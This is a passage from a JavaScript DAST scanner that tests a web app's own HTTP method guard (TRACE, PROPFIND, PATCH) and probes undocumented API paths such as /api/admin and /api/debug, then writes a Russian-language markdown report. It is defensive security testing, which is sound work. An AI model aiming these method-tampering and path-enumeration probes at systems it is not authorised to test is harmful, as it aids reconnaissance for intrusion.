  test("METHOD-API-PROPFIND", "method-guard", "ZAP max #54 (90028, DAV)", "high", "PROPFIND /api/connection", "не 200 и не 500 — DAV-глагол не мутирует и не исполняется на API-поверхности", `статус ${apiPropfind?.status ?? "—"}`, apiPropfind?.status !== 200 && apiPropfind?.status !== 500 ? "PASS" : "FAIL");

  const apiTrace = await fetch(`${BASE}/api/connection`, { method: "TRACE", redirect: "manual" }).catch(() => null);
  const apiTraceBody = apiTrace ? await apiTrace.text().catch(() => "") : "";
  test("METHOD-API-TRACE", "method-guard", "ZAP max #54 (TRACE-500 фреймворка)", "medium", "TRACE /api/connection", "не 200; тело фиксированное без отражения запроса (undici 'HTTP method is unsupported' — фреймворк; edge-гвард в nginx-профиле закрывает TRACE целиком)", `статус ${apiTrace?.status ?? "—"}, тело ${apiTraceBody.length} б: ${JSON.stringify(apiTraceBody.slice(0, 40))}`, apiTrace?.status !== 200 && apiTraceBody.length < 64 && !/TRACE|\//i.test(apiTraceBody) ? "PASS" : "FAIL");

  const pageTrace = await fetch(`${BASE}/`, { method: "TRACE", redirect: "manual" }).catch(() => null);
  const pageTraceBody = pageTrace ? await pageTrace.text().catch(() => "") : "";
  test("METHOD-PAGE-TRACE", "method-guard", "ZAP max #54 (TRACE-500 фреймворка)", "low", "TRACE /", "не 200; фиксированное короткое тело без отражения", `статус ${pageTrace?.status ?? "—"}, тело ${pageTraceBody.length} б`, pageTrace?.status !== 200 && pageTraceBody.length < 64 ? "PASS" : "FAIL");

  const pagePatch = await fetch(`${BASE}/`, { method: "PATCH", redirect: "manual" }).catch(() => null);
  const pagePatchBody = pagePatch ? await pagePatch.text().catch(() => "") : "";
  test("METHOD-PAGE-PATCH", "method-guard", "ZAP max #54 (90028)", "low", "PATCH / (страница)", "405 — метод-гвард proxy.ts (#54) режет глаголы вне allowlist на ВСЕХ маршрутизируемых путях (в #54 — 200 stateless-рендер, теперь строже); публ. контур — дублирующий гвард nginx", `статус ${pagePatch?.status ?? "—"}, длина ${pagePatchBody.length} б`, pagePatch?.status === 405 ? "PASS" : pagePatch?.status === 200 ? "INFO" : "FAIL");

  const pagePropfind = await fetch(`${BASE}/`, { method: "PROPFIND", redirect: "manual" }).catch(() => null);
  test("METHOD-PAGE-PROPFIND", "method-guard", "ZAP max #54 (90028, DAV)", "low", "PROPFIND / (страница)", "405 — как PATCH: метод-гвард прокси на каждом маршрутизируемом пути (в #54 — 200 stateless-рендер, теперь строже); DAV-семантика отсутствует", `статус ${pagePropfind?.status ?? "—"}`, pagePropfind?.status === 405 ? "PASS" : pagePropfind?.status === 200 ? "INFO" : "FAIL");

  const head = await fetch(`${BASE}/api/connection`, { method: "HEAD", redirect: "manual" }).catch(() => null);
  test("METHOD-HEAD-OK", "method-guard", "регресс allowlist", "medium", "HEAD /api/connection", "HEAD остаётся легитимным (не 405/500)", `статус ${head?.status ?? "—"}`, head?.status !== 405 && head?.status !== 500 && head?.status !== undefined ? "PASS" : "FAIL");

  const options = await fetch(`${BASE}/api/connection`, { method: "OPTIONS", redirect: "manual" }).catch(() => null);
  test("METHOD-OPTIONS-API", "method-guard", "ZAP max #54 (90028 DELETE)", "low", "OPTIONS /api/connection", "не 200 с телом (204 Next-деволт) — перечисление Allow ничего не даёт атакующему: сами методы под origin-gate/rate-limit/BFF-allowlist", `статус ${options?.status ?? "—"}`, options?.status === 204 || options?.status === 405 ? "PASS" : "FAIL");
}

/* ---------- NEW #68: ROGUE-API — ружейные эндпоинты недопустимы ---------- */
/* Волна зомби №9 занесла в релиз 0.28.13 неучтённый GET /api («Hello, world!») —
   undocumented-поверхность вне BFF-контура. Динамический инвариант: /api НЕ
   существует; API-контур строго {/api/connection, /api/grocy/*}. */

{
  const rogue = await call("GET", "/api");
  test("ROGUE-API-1", "rogue-api", "A01 / зомби-волна №9 (#68)", "high", "GET /api", "404 — корневого API-роута не существует (Hello-world-зомби из 0.28.13 удалён)", `статус ${rogue.status}; тело: ${JSON.stringify(rogue.text.slice(0, 60))}`, rogue.status === 404 ? "PASS" : "FAIL");
  await sleep(SLEEP);

  const rogueRoutes = ["/api/route", "/api/health", "/api/status", "/api/version", "/api/config", "/api/debug", "/api/metrics", "/api/admin", "/api/user", "/api/test"];
  for (const p of rogueRoutes) {
    const r = await call("GET", p);
    test(`ROGUE-API-${p.replace(/\W/g, "_")}`, "rogue-api", "A01 Broken Access Control / inventory diff (#68)", "medium", `GET ${p}`, "404 — роут вне контура {connection, grocy/*} не существует", `статус ${r.status}`, r.status === 404 ? "PASS" : r.status === 401 || r.status === 503 ? "PASS" : "FAIL");
    await sleep(SLEEP);
  }
  // Контур BFF жив: ровно два известных класса отвечают осмысленно
  const conn = await call("GET", "/api/connection");
  test("ROGUE-API-CONTOUR", "rogue-api", "инвентаризация API (#68)", "medium", "GET /api/connection", "осмысленный JSON-статус (200/503) — контур BFF на месте, 404 не съел легитимные роуты", `статус ${conn.status}, json: ${conn.json ? "есть" : "нет"}`, conn.status < 500 && conn.json !== null ? "PASS" : "FAIL");
}


const order = { FAIL: 0, PASS: 1, INFO: 2 };
const byGroup = new Map();
for (const r of results) {
  if (!byGroup.has(r.group)) byGroup.set(r.group, []);
  byGroup.get(r.group).push(r);
}
const fails = results.filter((r) => r.verdict === "FAIL");
const highs = fails.filter((r) => r.severity === "high" || r.severity === "critical");

const md = [];
md.push(`# DAST-отчёт — итерация #71: зачистка находки «CSP Header Not Set» (статические маршруты, nginx-edge)${LABEL ? ` (цель: ${LABEL})` : ""} (RULES.md 7.3)`);
md.push("");
md.push(`Дата: ${new Date().toISOString().slice(0, 19)}Z · цель: ${BASE}${LABEL ? ` (${LABEL})` : ""} · сканер: scripts/dast-71.mjs (наследует #70/#68 полностью — все серии)`);
md.push("Методики/payload-классы: полное наследие #54→#68→#70 (PAT-корпус, WSTG, cookie-tamper, XFF-boundary, KIOSK/LOGIN-GATE/METHOD-GUARD/ROGUE-API) · NEW #71: STATIC-CSP-серия — инвариант «CSP присутствует на КАЖДОМ классе ответов» (находка прод-аудита за nginx-edge: исключения nonce-matcher'а уходили без CSP; фикс — статичные CSP next.config.ts, контракт — tests/unit/csp-static-assets.test.ts).");
md.push("");
md.push(`Тестов: ${results.length} · FAIL: ${fails.length} · PASS: ${results.filter((r) => r.verdict === "PASS").length} · INFO: ${results.filter((r) => r.verdict === "INFO").length}`);
md.push("");
md.push("## Карта покрытия (эволюция #34 → #46)");
md.push("");
md.push("| Группа | Источник методики | #34 | #46 |");
md.push("|---|---|---|---|");
md.push("| Security-заголовки / методы / traversal / SSRF / CORS / CRLF / XSS / HPP / cookie / disclosure / cache / DoS | PAT + ZAP + WSTG | ✅ 129 тестов | ✅ наследие без изменений |");
md.push("| Verb tampering / host-header / CT-confusion / origin-gate / JSON / session / maps / banner | #33 | ✅ | ✅ наследие |");
md.push("| SSRF актив / rate-limit / no-store / namespace-гвард | #34 | ✅ | ✅ наследие |");
md.push("| PAT-CORPUS-RUN traversal | PAT Intruders (dotdotpwn + exotic) | инлайн-векторы | ✅ NEW — 24 пейлоада из файлов корпуса |");
md.push("| PAT-CORPUS-RUN XSS | PAT Intruders (JHADDIX + polyglots) | 4 инлайн | ✅ NEW — 25 пейлоадов из файлов корпуса |");
md.push("| Cookie-tamper | OWASP A02 Cryptographic Failures | — | ✅ NEW — 3 вектора подделки + fail-secure |");
md.push("| XFF-boundary (nginx-схема) | OWASP A05 / PAT CSRF / #45 | — | ✅ NEW — 4 теста (спуф-префиксы, host-match, direct-бакет) |");
md.push("| KIOSK (демо-киоск DEMO_MODE) | итерация #54 | — | ✅ NEW — 8 тестов (гейт, fail-closed входы, приоритет cookie, DELETE-статус) |");
md.push("| LOGIN-GATE (экран входа #53) | OWASP A02/ATHN | — | ✅ NEW — 6 тестов (режимы формы, 400-мусор, cookie-флаги, цикл вход/выход) |");
md.push("| METHOD-GUARD (граница глаголов) | ZAP max #54 / RFC 9110 | — | ✅ NEW — 8 тестов (API: PATCH→405/DAV/TRACE-инварианты; страницы: stateless-рендер — диспозиция + nginx edge) |");
md.push("| ROGUE-API (инвентарь API-контура) | A01 / зомби-волна №9 | — | ✅ NEW #68 — 12 тестов (GET /api → 404, веер лазеечных путей, живость контура BFF) |");
md.push("| STATIC-CSP (полное покрытие заголовком) | #71 prod header-scan за nginx-edge | — | ✅ NEW #71 — 12 тестов (sw.js 'self', инертные 'none', HTML остаётся nonce-CSP) |");
md.push("");
for (const [group, items] of byGroup) {
  md.push(`## Группа: ${group}`);
  md.push("");
  md.push("| ID | Запрос | Ожидание | Наблюдение | Вердикт |");
  md.push("|----|--------|----------|------------|---------|");
  for (const t of items.sort((a, b) => order[a.verdict] - order[b.verdict])) {
    md.push(`| ${t.id} | ${t.request.replace(/\|/g, "\\|")} | ${t.expectation.replace(/\|/g, "\\|")} | ${String(t.observed).replace(/\|/g, "\\|")} | ${t.verdict} |`);
  }
  md.push("");
}

mkdirSync(OUT_DIR, { recursive: true });
const outName = LABEL ? `dast-report-${LABEL}.md` : "dast-report.md";
writeFileSync(join(OUT_DIR, outName), md.join("\n"), "utf8");

console.log(`DAST-71${LABEL ? ` (${LABEL})` : ""}: тестов ${results.length}, FAIL ${fails.length}, INFO ${results.filter((r) => r.verdict === "INFO").length}`);
for (const t of fails) console.log(`  [FAIL/${t.severity}] ${t.id} — ${t.observed}`);
console.log(`Отчёт: docs/project/security-qa-71/${outName}`);
process.exit(highs.length > 0 ? 1 : 0);
